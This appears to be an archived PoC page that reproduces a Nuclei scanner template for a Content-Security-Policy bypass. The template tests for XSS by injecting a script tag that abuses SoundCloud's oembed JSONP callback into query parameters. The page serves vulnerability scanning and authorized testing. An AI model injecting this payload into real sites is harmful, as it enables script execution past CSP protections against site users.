---
title: 'soundcloud-csp-bypass: Content-Security-Policy Bypass - SoundCloud'
cve: ''
severity: 中危
type: ''
vendor: ''
product: soundcloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/soundcloud-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/zqijuu01OVsubB2VLgR6rN9CThgedEKgdq3uldK2dDFerwenSj3_1HJ5h2_gKUQRA-ydghWEFjTfbuZv9jW6DvtPC7ywDkV28xQ9mSneY38K0Kc
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-soundcloud_26667
- https://s4e.io/tools/soundcloud-content-security-policy-bypass-scanner
- https://help.soundcloud.com/hc/en-us/articles/115003565628-Content-security
---

# soundcloud-csp-bypass: Content-Security-Policy Bypass - SoundCloud

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zqijuu01OVsubB2VLgR6rN9CThgedEKgdq3uldK2dDFerwenSj3_1HJ5h2_gKUQRA-ydghWEFjTfbuZv9jW6DvtPC7ywDkV28xQ9mSneY38K0Kc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：soundcloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: soundcloud-csp-bypass

info:
  name: Content-Security-Policy Bypass - SoundCloud
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,soundcloud,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "soundcloud.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: soundcloud_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://soundcloud.com/oembed?format=js&callback=alert&url=https://soundcloud.com/rich-the-kid/plug-walk-1"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "soundcloud_csp_xss == true"
# digest: 4a0a00473045022100878a05b9974f780927ad7b77b92c0454d03be5b514542e4d5072eb80799bb934022022a05b70ab932459b485816948469e57a9010866b7433e806803197efe7a8f17:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_soundcloud-csp-bypass-content-security-policy-bypass-soundcloud.yaml`](../../pocs/2025/2025_soundcloud-csp-bypass-content-security-policy-bypass-soundcloud.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/soundcloud-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-soundcloud_26667
- https://s4e.io/tools/soundcloud-content-security-policy-bypass-scanner
- https://help.soundcloud.com/hc/en-us/articles/115003565628-Content-security
